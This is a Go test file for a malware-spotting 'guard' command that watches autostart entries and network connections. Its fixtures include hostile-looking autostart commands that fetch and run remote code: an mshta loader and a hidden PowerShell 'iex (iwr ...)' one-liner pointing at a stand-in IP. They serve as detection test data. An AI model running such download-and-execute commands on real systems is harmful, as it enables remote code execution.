package cli

import (
	"bytes"
	"encoding/json"
	"net/netip"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/internal/guard"
)

// watched is a computer that a test can change between two looks.
type watched struct {
	starts      []guard.Start
	connections []guard.Connection
	unread      []string // of the connections
	listeners   []guard.Listener
	unseen      []string // of the listeners
	settings    string
	looks       int // at the programs that start by themselves
}

// guard runs "oopsdex guard". Before each look after the first, it does the next step. After the last
// one, somebody presses Ctrl+C.
func (w *watched) guard(folder string, args []string, steps ...func()) (int, string, string) {
	var out, errOut bytes.Buffer
	app := App{Handbook: os.DirFS("../.."), Stdin: strings.NewReader(""), Stdout: &out, Stderr: &errOut,
		Computer: &Computer{
			Starts:      func() ([]guard.Start, []string) { w.looks++; return w.starts, nil },
			Connections: func() ([]guard.Connection, []string) { return w.connections, w.unread },
			Listeners:   func() ([]guard.Listener, []string) { return w.listeners, w.unseen },
			Home:        w.settings, Known: filepath.Join(w.settings, "guard.json")},
		Wait: func() bool {
			if len(steps) == 0 {
				return false
			}
			if steps[0] != nil {
				steps[0]()
			}
			steps = steps[1:]
			return true
		}}
	code := app.Run(append([]string{"guard", folder}, args...))
	return code, out.String(), errOut.String()
}

func talks(program string, pid int, address string) guard.Connection {
	return guard.Connection{Program: program, Name: program[strings.LastIndexAny(program, `\/`)+1:], PID: pid, Remote: netip.MustParseAddrPort(address)}
}

func TestGuardWatch(t *testing.T) {
	shop := t.TempDir()
	editor := guard.Start{Name: "Editor", Command: `C:\Program Files\Editor\editor.exe`, Program: `C:\Program Files\Editor\editor.exe`, From: "HKCU"}
	bad := guard.Start{Name: "Loader", Command: "mshta https://203.0.113.24/a.hta", Program: "mshta", From: "HKCU"}
	w := &watched{settings: t.TempDir(), starts: []guard.Start{editor, bad}, unread: []string{"the path of svchost.exe"},
		connections: []guard.Connection{talks(`C:\Program Files\Editor\editor.exe`, 7, "203.0.113.80:443")}}
	args := []string{"--watch"}

	code, out, errOut := w.guard(shop, args, nil, nil, nil, nil, nil, nil, nil)
	if code != exitOK || strings.Count(out, "Loader starts by itself") != 1 || strings.Contains(out, "editor.exe") || w.looks != 2 {
		t.Errorf("nothing is new: exit code %d, %d looks\n%s", code, w.looks, out)
	}
	for _, want := range []string{"Ctrl+C ends it", "oopsdex guard --connections"} {
		if !strings.Contains(errOut, want) {
			t.Errorf("%q is missing in %q", want, errOut)
		}
	}

	w.starts = []guard.Start{editor}
	code, out, _ = w.guard(shop, args,
		func() {
			w.connections = append(w.connections, talks(`C:\Users\Sara\AppData\Local\Temp\a.exe`, 4242, "203.0.113.24:443"))
		},
		func() {
			w.starts = append(w.starts, bad, guard.Start{Name: "Notes", Command: "notes.exe --key=ghp_" + strings.Repeat("a1B2", 9), Program: "notes.exe", Script: `C:\Notes\a.js`, From: "HKCU"})
		},
		nil, nil, nil, nil,
		func() {
			w.starts = append([]guard.Start{{Name: "Editor", Command: `C:\Program Files\Editor\editor.exe --quiet`, From: "HKCU"}}, w.starts[1:]...)
			w.starts = append(w.starts, guard.Start{Name: "Both", From: "HKCU", Command: `powershell -w hidden -c "iex (iwr https://203.0.113.24/a)"`})
		},
		nil, nil, nil, nil, nil)
	if code != exitOK {
		t.Errorf("exit code %d", code)
	}
	at := 0
	for _, want := range []string{
		"It found no sign of malware.\n  That doesn't mean that there is none",
		"  a.exe talks to 203.0.113.24:443\n  C:\\Users\\Sara\\AppData\\Local\\Temp\\a.exe\n  Running as PID 4242\n",
		"It runs from a folder for temporary files",
		`oopsdex guard --trust "C:\Users\Sara\AppData\Local\Temp\a.exe"`,
		"  Loader starts by itself: it loads a program from the internet at each start\n",
		"  Notes starts by itself now\n",
		"\n  Runs C:\\Notes\\a.js\n  Started by HKCU\n",
		"It has no known sign of malware. If you just installed or updated something, this is normal.",
		"  Editor starts with another command now\n",
		"  Both starts by itself: it starts a hidden command\n",
		"It also has this sign: it loads a program from the internet at each start\n",
	} {
		i := strings.Index(out[at:], want)
		if i < 0 {
			t.Fatalf("%q is missing, or in the wrong place:\n%s", want, out)
		}
		at += i
	}
	if n := strings.Count(out, " starts ") + strings.Count(out, " talks to "); n != 7 { // 5 events, and 2 more in their signs
		t.Errorf("%d titles, so something is there twice:\n%s", n, out)
	}
	if strings.Contains(out, "a1B2a1B2") {
		t.Errorf("a token is shown:\n%s", out)
	}
}

func TestGuardWatchTrust(t *testing.T) {
	shop := t.TempDir()
	mine := filepath.Join(shop, "mine")
	if err := os.WriteFile(mine, []byte("one"), 0o755); err != nil {
		t.Fatal(err)
	}
	w := &watched{settings: t.TempDir()}
	open := func() { w.connections = []guard.Connection{talks(mine, 7, "203.0.113.24:443")} }
	_, out, _ := w.guard(shop, []string{"--watch"}, open)
	if !strings.Contains(out, "mine talks to 203.0.113.24:443") {
		t.Skipf("the temporary folder of this computer is somewhere else: %s\n%s", mine, out)
	}
	w.connections = nil // it can be closed when somebody reads about it
	if code, out, errOut := w.guard(shop, []string{"--trust", mine}); code != exitOK || !strings.Contains(out, "leaves out "+mine) {
		t.Errorf("exit code %d, %q, %q", code, out, errOut)
	}
	if _, out, _ := w.guard(shop, []string{"--watch"}, open); strings.Contains(out, "talks to") {
		t.Errorf("somebody knows it, and it is still there:\n%s", out)
	}
}

func TestGuardConnections(t *testing.T) {
	const browser = `C:\Program Files\Browser\browser.exe`
	w := &watched{settings: t.TempDir(), unread: []string{"the path of svchost.exe"}, connections: []guard.Connection{
		talks("svchost.exe", 900, "203.0.113.9:443"),
		talks(browser, 31, "203.0.113.80:443"),
		talks(browser, 30, "[2001:db8::24]:443"),
		talks(browser, 30, "203.0.113.80:443"),
	}}
	w.connections[0].Program = ""
	code, out, _ := w.guard(".", []string{"--connections"})
	want := `● 2 programs have open connections right now

● browser.exe (PID 30, 31)
  C:\Program Files\Browser\browser.exe
  → 203.0.113.80:443  (2 connections)
  → [2001:db8::24]:443

● svchost.exe (PID 900)
  → 203.0.113.9:443

● It couldn't read these. Mostly, they need an administrator:
  the path of svchost.exe

  Next:  See which programs others in your network can try to reach: oopsdex guard --ports
`
	if code != exitOK || out != want || w.looks != 0 {
		t.Errorf("exit code %d, got:\n%s\nwant:\n%s", code, out, want)
	}

	_, out, _ = w.guard(".", []string{"--connections", "--json"})
	var got struct {
		Programs []talker
		Unread   []string
	}
	if err := json.Unmarshal([]byte(out), &got); err != nil || len(got.Programs) != 2 || len(got.Unread) != 1 ||
		got.Programs[0].Program != browser || len(got.Programs[0].Connections) != 3 || !reflect.DeepEqual(got.Programs[0].Connections[0], jsonRemote{PID: 30, Address: "203.0.113.80", Port: 443}) {
		t.Errorf("--json: %v\n%s", err, out)
	}

	w.connections, w.unread = nil, nil
	if _, out, _ = w.guard(".", []string{"--connections"}); out != "● Oopsdex sees no program with an open connection right now.\n" {
		t.Errorf("no connection: got %q", out)
	}
	if _, out, _ = w.guard(".", []string{"--connections", "--json"}); strings.Join(strings.Fields(out), "") != `{"programs":[],"unread":[]}` {
		t.Errorf("no connection: got %s", out)
	}

	for _, wrong := range [][]string{{"--watch", "--json"}, {"--watch", "--connections"}, {"--trust", "x", "--watch"}, {"--trust", "x", "--connections"}} {
		if code, out, errOut := w.guard(".", wrong); code != exitFailure || out != "" || !strings.HasPrefix(errOut, "Error: ") {
			t.Errorf("%q: exit code %d, %q, %q", wrong, code, out, errOut)
		}
	}
}

func TestGuardConnectionsUDP(t *testing.T) {
	quic := func(program string, pid int, address string) guard.Connection {
		c := talks(program, pid, address)
		c.UDP = true
		return c
	}
	const firefox = "/usr/lib/firefox/firefox"
	w := &watched{settings: t.TempDir(), unread: []string{guard.Behind + "192.168.1.1:53 (UDP)"}, connections: []guard.Connection{
		quic(firefox, 31, "203.0.113.80:443"),
		quic(firefox, 30, "[2001:db8::24]:443"),
		quic(firefox, 30, "203.0.113.80:443"),
		talks(firefox, 30, "203.0.113.80:443"),
	}}
	code, out, _ := w.guard(".", []string{"--connections"})
	want := `● 1 program has an open connection right now

● firefox (PID 30, 31)
  /usr/lib/firefox/firefox
  → 203.0.113.80:443
  → 203.0.113.80:443 (UDP)  (2 connections)
  → [2001:db8::24]:443 (UDP)

● It couldn't read these. Mostly, they need an administrator:
  the program that talks to 192.168.1.1:53 (UDP)

  Next:  See which programs others in your network can try to reach: oopsdex guard --ports
`
	if code != exitOK || out != want {
		t.Errorf("exit code %d, got:\n%s\nwant:\n%s", code, out, want)
	}

	_, out, _ = w.guard(".", []string{"--connections", "--json"})
	var got struct{ Programs []talker }
	wantJSON := []jsonRemote{{PID: 30, Address: "203.0.113.80", Port: 443}, {PID: 30, Address: "203.0.113.80", Port: 443, UDP: true},
		{PID: 31, Address: "203.0.113.80", Port: 443, UDP: true}, {PID: 30, Address: "2001:db8::24", Port: 443, UDP: true}}
	if err := json.Unmarshal([]byte(out), &got); err != nil || len(got.Programs) != 1 || !reflect.DeepEqual(got.Programs[0].Connections, wantJSON) ||
		strings.Count(out, `"udp": true`) != 3 {
		t.Errorf("--json: %v\n%s", err, out)
	}
	w.connections = w.connections[3:]
	if _, out, _ = w.guard(".", []string{"--connections", "--json"}); strings.Contains(out, "udp") {
		t.Errorf("TCP alone has no new field:\n%s", out)
	}

	// --watch warns once for a program in an unusual place, also if it has several.
	w.connections, w.unread = nil, nil
	_, out, _ = w.guard(t.TempDir(), []string{"--watch"}, func() {
		w.connections = []guard.Connection{quic("/tmp/.x/quic", 4242, "203.0.113.24:443"), quic("/tmp/.x/quic", 4242, "203.0.113.25:443")}
	}, nil, nil)
	if strings.Count(out, "quic talks to 203.0.113.24:443 (UDP)") != 1 || strings.Contains(out, "203.0.113.25") {
		t.Errorf("--watch:\n%s", out)
	}
}

func TestGuardConnectionsWithNames(t *testing.T) {
	list := []guard.Connection{talks("/usr/bin/node", 7, "203.0.113.12:5432"), talks("/usr/bin/node", 7, "203.0.113.13:443")}
	var out bytes.Buffer
	settings := t.TempDir()
	c := &Computer{Home: settings, Known: filepath.Join(settings, "guard.json"),
		Connections: func() ([]guard.Connection, []string) { return list, nil },
		Names: func([]netip.Addr) (map[netip.Addr][]string, string) {
			return map[netip.Addr][]string{netip.MustParseAddr("203.0.113.12"): {"a.example", "b.example", "c.example", "d.example"}}, "Some names are missing."
		}}
	app := App{Handbook: os.DirFS("../.."), Computer: c, Stdin: strings.NewReader(""), Stdout: &out, Stderr: &out}
	if code := app.Run([]string{"guard", "--connections"}); code != exitOK {
		t.Fatalf("exit code %d\n%s", code, out.String())
	}
	for _, want := range []string{"203.0.113.12:5432  probably a.example, b.example, c.example and 1 more\n",
		"203.0.113.13:443\n", "\nSome names are missing.\n"} {
		if !strings.Contains(out.String(), want) {
			t.Errorf("no %q in:\n%s", want, out.String())
		}
	}
}
